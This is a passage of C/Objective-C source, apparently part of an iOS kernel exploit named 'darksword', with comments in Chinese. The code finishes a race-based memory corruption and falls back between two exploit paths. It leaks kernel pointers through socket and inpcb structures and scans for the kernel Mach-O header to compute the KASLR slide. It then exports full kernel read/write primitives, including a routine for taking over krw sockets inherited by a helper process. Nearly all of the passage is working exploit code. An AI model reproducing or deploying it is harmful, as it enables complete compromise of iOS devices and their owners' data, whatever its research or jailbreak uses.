            // ★ 不再直接放弃：pe_v2（marker 法）在某些机器上钉不住 2GB 页，
            //   官方 Filza 在 A18 只走 pe_v2，但我们两条路都在，
            //   这里退回通用路径 pe_v1（喷 socket + 8×128MB 搜索映射）再试一次。
            pe_log("pe_a18 没拿到 wired 页 → 退回 pe_v1 再试一次");
            ds_stage("pe:a18-failed-try-v1");
            uwrite64((uint64_t)go_sync_ptr, 0);
            uwrite64((uint64_t)race_sync_ptr, 1);
            pthread_join(free_thread_jsthread, NULL);
            close(write_fd);
            close(read_fd);
            pe_init();
            ds_stage("pe:v1-enter");
            pe_v1();
            ds_progresssafe(0.70);
        }
    } else {
        pe_log("device=%s → 走通用路径 pe_v1（8 × 128MB 搜索映射）", device_machine);
        pe_init();
        ds_progresssafe(0.30);
        pe_v1();
        ds_progresssafe(0.70);
    }


    pe_log("highest_success_idx: %llu", highest_success_idx);
    pe_log("success_read_count: %llu", success_read_count);

    uwrite64((uint64_t)go_sync_ptr, 0);
    uwrite64((uint64_t)race_sync_ptr, 1);
    pthread_join(free_thread_jsthread, NULL);

    close(write_fd);
    close(read_fd);

    ds_progresssafe(0.80);
    pe_log("walking kernel structures...");

    control_socket_pcb = early_kread64(rw_socket_pcb + off_inpcb_inp_list_le_next);
    pe_log("control_socket_pcb: 0x%llx", control_socket_pcb);

    uint64_t text_ptr = 0;
    if (get_darwin_major_version() >= 23) {
        uint64_t pcbinfo_pointer = early_kread64(control_socket_pcb + off_inpcb_inp_pcbinfo);
        uint64_t ipi_zone = early_kread64(pcbinfo_pointer + off_inpcbinfo_ipi_zone);
        text_ptr = early_kread64(ipi_zone + off_kalloc_type_view_kt_zv_zv_name);

        pe_log("pcbinfo_pointer: 0x%llx", pcbinfo_pointer);
        pe_log("ipi_zone: 0x%llx", ipi_zone);
        pe_log("zv_name: 0x%llx", text_ptr);
    } else {
        uint64_t socket_ptr = early_kread64(control_socket_pcb + off_inpcb_inp_socket);
        uint64_t proto_ptr = early_kread64(socket_ptr + off_socket_so_proto);
        uint64_t raw_text_ptr = early_kread64(proto_ptr + off_protosw_pr_input);
        text_ptr = xpaci(raw_text_ptr);

        pe_log("socket_ptr: 0x%llx", socket_ptr);
        pe_log("proto_ptr: 0x%llx", proto_ptr);
        pe_log("raw_text_ptr: 0x%llx", raw_text_ptr);
        pe_log("text_ptr: 0x%llx", text_ptr);
    }

    kernel_base = text_ptr & 0xFFFFFFFFFFFFC000ULL;
    pe_log("searching for kernel mach-o header from 0x%llx...", kernel_base);
    int search_iters = 0;
    uint64_t fallback_execute_base = 0;
    while (search_iters < 0x10000) {
        uint64_t magic = early_kread64(kernel_base);
        if (magic == 0x100000cfeedfacfULL) {
            uint64_t cpuinfo = early_kread64(kernel_base + 8);
            uint32_t file_type = (uint32_t)(cpuinfo >> 32);
            pe_log("candidate mach-o at 0x%llx: filetype=%u cpuinfo=0x%llx (iter=%d)", kernel_base, file_type, cpuinfo, search_iters);
            if (file_type == 0xC) {
                pe_log("found mh_fileset header at 0x%llx", kernel_base);
                break;
            }
            if (file_type == 0x2 && fallback_execute_base == 0) {
                fallback_execute_base = kernel_base;
            }
        }
        kernel_base -= PAGE_SZ;
        search_iters++;
    }
    if (search_iters >= 0x10000) {
        if (fallback_execute_base != 0) {
            kernel_base = fallback_execute_base;
            pe_log("no mh_fileset found, falling back to mh_execute at 0x%llx", kernel_base);
        } else {
            pe_log("kernel base search exhausted after %d iterations!", search_iters);
            return -1;
        }
    }

    if ((kernel_base >> 48) == 0xFFFE) {
        kernel_slide = kernel_base - 0xfffffe0007004000ULL;
        pe_log("(m-series) detected via kernel_base 0x%llx", kernel_base);
    } else {
        kernel_slide = kernel_base - 0xfffffff007004000ULL;
    }

    uint64_t a = kernel_base;
    uint64_t b = our_task;
    uint64_t c = our_proc;

    uint64_t addrs[3] = { a, b, c };

    uint64_t highest = 0;

    for (int i = 0; i < 3; i++) {
        uint64_t v = addrs[i];

        for (int bit = 63; bit >= 0; bit--) {
            if (v & (1ULL << bit)) {
                if (bit > highest)
                    highest = bit;
                break;
            }
        }
    }

    uint64_t va_bits = highest + 1;

    if ((a >> va_bits) != 0)
        va_bits++;

    uint64_t t1sz_boot = 64 - va_bits;

    pe_log("t1sz_boot: 0x%llx", t1sz_boot);
    pe_log("kernel_base:  0x%llx", kernel_base);
    pe_log("kernel_slide: 0x%llx", kernel_slide);
    ds_progresssafe(0.99);
    krw_sockets_leak_forever();

    g_ds_ready = true;
    pe_log("kernel r/w is ready!");
    ds_progresssafe(0.99);

    our_proc = proc_self();
    if (!our_proc) {
        pe_log("our_proc lookup failed");
        return 0;
    }
    our_task = task_self();
    if (!our_task) {
        pe_log("our_task lookup failed");
        return 0;
    }

    pe_log("our_proc: 0x%llx", our_proc);
    pe_log("our_task: 0x%llx", our_task);
    // ★ v131：在把 primitives 交给 launchd 之前，先把「页表翻译安全读」装上。
    //   RemoteCall 初始化会读 launchd 的 gadget 页；老实现每读一页就改一次 launchd 的
    //   vm_map_entry（不回滚）→ 内核 UAF → 重启。装上之后读全走页表翻译，一页也不碰。
    //   失败不影响起爆流程（只是退回老路径）。
    if (jf_early_install_safe_reader) {
        bool ok = jf_early_install_safe_reader();
        pe_log("safe-reader preinstall: %s", ok ? "ok" : "failed (fallback to legacy read)");
    }

    // ★ v193：Filza 的 kexploit_opa334 不起爆后不转移 primitives（没有 launchd stash），
    //   这里跟着删掉，保持"每次进程起来重新起爆"的原样。
    return 0;
}

int ds_run(void) {
    g_ds_ready = false;
    g_pe_a18_failed = 0;
    ds_progresssafe(0.0);
    random_marker = ((uint64_t)arc4random() << 32) | arc4random();
    wired_page_marker = ((uint64_t)arc4random() << 32) | arc4random();
    target_file_size = PAGE_SZ * 2;

    default_file_content = calloc(1, target_file_size);
    for (uint64_t i = 0; i < target_file_size; i += 8)
        *(uint64_t *)(default_file_content + i) = random_marker;

    pe_log("starting darksword");
    pe_log("offsets: inpcb.icmp6filt=0x%x socket.usecount=0x%x socket.proto=0x%x protosw.input=0x%x",
           off_inpcb_inp_depend6_inp6_icmp6filt,
           off_socket_so_usecount,
           off_socket_so_proto,
           off_protosw_pr_input);
    int result = pe();
    if (result != 0) {
        ds_progresssafe(0.99);
    }

    free(default_file_content);
    default_file_content = NULL;
    return result;
}

bool ds_is_ready(void) {
    return g_ds_ready;
}

// ★ v191：给上层一个"能不能起爆"的前置体检。
//   判据只有一个：IOSurface 能不能把页钉住。钉不住就别跑 pe_v2——
//   2GB 页不 wired，OOB 扫描读到 marker 后去 deallocate/写它 = 踩空 = panic = 重启。
bool ds_iosurface_ok(void) {
    void *probe = calloc(1, PAGE_SZ);
    if (!probe) return false;
    uint64_t before = g_surface_fail;
    IOSurfaceRef s = create_surface_with_address((uint64_t)probe, PAGE_SZ);
    if (s) CFRelease(s);
    g_surface_fail = before;
    free(probe);
    return s != NULL;
}

uint64_t ds_get_kernel_base(void) {
    return kernel_base;
}

uint64_t ds_get_kernel_slide(void) {
    return kernel_slide;
}

uint64_t ds_kread64(uint64_t address) {
    return early_kread64(address);
}

uint32_t ds_kread32(uint64_t address) {
    uint32_t value = 0;
    early_kread(address, &value, 4);
    return value;
}

uint16_t ds_kread16(uint64_t addr) {
    uint16_t val = 0;
    early_kread(addr, &val, sizeof(val));
    return val;
}

uint8_t ds_kread8(uint64_t addr) {
    uint32_t low = ds_kread32(addr);
    return (uint8_t)(low & 0xFF);
}

void ds_kwrite64(uint64_t address, uint64_t value) {
    early_kwrite64(address, value);
}

void ds_kwrite32(uint64_t address, uint32_t value) {
    uint8_t buf[EARLY_KRW_LENGTH];
    early_kread(address, buf, EARLY_KRW_LENGTH);
    *(uint32_t *)buf = value;
    early_kwrite32bytes(address, buf);
}

void ds_kwrite16(uint64_t addr, uint16_t val) {
    uint8_t tmp[EARLY_KRW_LENGTH];
    early_kread(addr, tmp, EARLY_KRW_LENGTH);
    *(uint16_t *)tmp = val;
    early_kwrite32bytes(addr, tmp);
}

void ds_kwrite8(uint64_t what, uint8_t val) {
    uint64_t addr = early_kread64(what);
    early_kwrite64(what, (addr & 0xFFFFFFFFFFFFFF00ULL) | (uint64_t)val);
}

void ds_kread(uint64_t address, void *buffer, uint64_t size) {
    kread_length(address, buffer, size);
}

void ds_kwrite(uint64_t address, void *buffer, uint64_t size) {
    kwrite_length(address, buffer, size);
}

void ds_kreadbuf(uint64_t addr, void *buf, uint64_t len) {
    for (size_t off = 0; off < len; off += 8) {
        uint64_t val = early_kread64(addr + off);
        size_t chunk = (len - off >= 8) ? 8 : (len - off);
        memcpy((uint8_t *)buf + off, &val, chunk);
    }
}

void ds_kwritebuf(uint64_t addr, const void *buf, uint64_t len) {
    for (size_t off = 0; off < len; off += 8) {
        uint64_t val = 0;
        size_t chunk = (len - off >= 8) ? 8 : (len - off);
        memcpy(&val, (const uint8_t *)buf + off, chunk);
        if (chunk == 8) {
            early_kwrite64(addr + off, val);
        } else {
            uint64_t original = early_kread64(addr + off);
            uint64_t mask = (1ULL << (chunk * 8)) - 1;
            early_kwrite64(addr + off, (original & ~mask) | (val & mask));
        }
    }
}

void ds_khexdump(uint64_t addr, size_t size) {
    void *data = malloc(size);

    for (size_t off = 0; off < size; off += 8) {
        uint64_t val = early_kread64(addr + off);
        size_t chunk = (size - off >= 8) ? 8 : (size - off);
        memcpy((uint8_t *)data + off, &val, chunk);
    }

    char ascii[17];
    size_t i, j;
    ascii[16] = '\0';

    for (i = 0; i < size; ++i) {
        if ((i % 16) == 0) {
            printf("[0x%016llx+0x%03zx] ", addr, i);
        }

        printf("%02X ", ((unsigned char*)data)[i]);
        if (((unsigned char*)data)[i] >= ' ' && ((unsigned char*)data)[i] <= '~') {
            ascii[i % 16] = ((unsigned char*)data)[i];
        } else {
            ascii[i % 16] = '.';
        }

        if ((i+1) % 8 == 0 || i+1 == size) {
            printf(" ");
            if ((i+1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i+1 == size) {
                ascii[(i+1) % 16] = '\0';
                if ((i+1) % 16 <= 8) {
                    printf(" ");
                }
                for (j = (i+1) % 16; j < 16; ++j) {
                    printf("   ");
                }
                printf("|  %s \n", ascii);
            }
        }
    }

    free(data);
}

uint64_t ds_kreadptr(uint64_t va) {
    return xpaci(ds_kread64(va));
}

uint64_t ds_kreadsmrptr(uint64_t va) {
    uint64_t value = ds_kreadptr(va);
    uint64_t bits = (smr_base << (62-t1sz_boot));

    if((value & bits) == 0) {
        return ((value & (0xFFFFFFFFFFFFC000 & ~bits)) | bits);
    }
    return (value & 0xFFFFFFFFFFFFFFE0);
}

void ds_kwritezoneelement(uint64_t dst, const void *src, uint64_t len) {
    if (len < EARLY_KRW_LENGTH) {
        printf("ds_kwritezoneelement: len < 0x20 not supported\n");
        return;
    }

    uint8_t tmpBuf[EARLY_KRW_LENGTH];
    uint64_t remaining = len;
    uint64_t offset = 0;

    while (remaining != 0) {
        uint64_t writeSize = (remaining >= EARLY_KRW_LENGTH)
                             ? EARLY_KRW_LENGTH
                             : (remaining % EARLY_KRW_LENGTH);

        uint64_t writeDst = dst + offset;
        uint64_t srcOff   = offset;

        if (writeSize != EARLY_KRW_LENGTH) {
            uint64_t adjust = EARLY_KRW_LENGTH - writeSize;
            writeDst -= adjust;
            srcOff   -= adjust;

            ds_kreadbuf(writeDst, tmpBuf, EARLY_KRW_LENGTH);
            memcpy(tmpBuf + adjust, (const uint8_t *)src + offset, writeSize);
            early_kwrite32bytes(writeDst, tmpBuf);
        } else {
            early_kwrite32bytes(writeDst, (void *)((const uint8_t *)src + srcOff));
        }

        remaining -= writeSize;
        offset    += writeSize;
    }
}

uint64_t ds_kallocarrdec(uint64_t ptr) {
    uint64_t shift = 64 - t1sz_boot - 1;
    uint64_t zone_mask = 1ULL << shift;

    if (ptr & zone_mask) {
        ptr &= ~0x1FULL;
    } else {
        ptr &= ~0x3FFFULL;
        ptr |= zone_mask;
    }
    return ptr;
}

uint64_t ds_get_pcbinfo(void) {
    return early_kread64(control_socket_pcb + off_inpcb_inp_pcbinfo);
}

uint64_t ds_get_rw_socket_pcb(void) {
    return rw_socket_pcb;
}

uint64_t ds_get_our_proc(void) {
    return our_proc;
}

uint64_t ds_get_our_task(void) {
    return our_task;
}

// used by a spawned helper that inherited the krw sockets: no exploit run,
// just take over the primitive and prove it reads the kernel header.
bool ds_adopt_krw(int ctrl_fd, int rwfd, uint64_t kbase, uint64_t kslide) {
    if (ctrl_fd < 0 || rwfd < 0 || !kbase) return false;

    control_socket = ctrl_fd;
    rw_socket = rwfd;
    kernel_base = kbase;
    kernel_slide = kslide;
    g_ds_ready = true;

    @try {
        uint32_t magic = 0;
        early_kread(kernel_base, &magic, sizeof(magic));
        if (magic != 0xFEEDFACF) {
            printf("(ds) adopted krw returned bad magic: 0x%x\n", magic);
            g_ds_ready = false;
            return false;
        }
    } @catch (NSException *exception) {
        printf("(ds) adopted krw threw: %s\n", exception.reason.UTF8String);
        g_ds_ready = false;
        return false;
    }

    return true;
}

bool ds_isvalid(uint64_t value) {
    if (!value) {
        return false;
    }

    // Kernel and zone addresses used by supported arm64/arm64e systems are
    // canonical in the 0xffffff... range (0xfffffe... on M-series layouts).
    // Checking only the top 16 bits also accepts PAC-contaminated values such
    // as 0xffffaf..., which copy_validate_kernel_addr rejects with a panic.
    uint64_t prefix = value >> 40;
    return prefix == 0xFFFFFFULL || prefix == 0xFFFFFEULL;
}
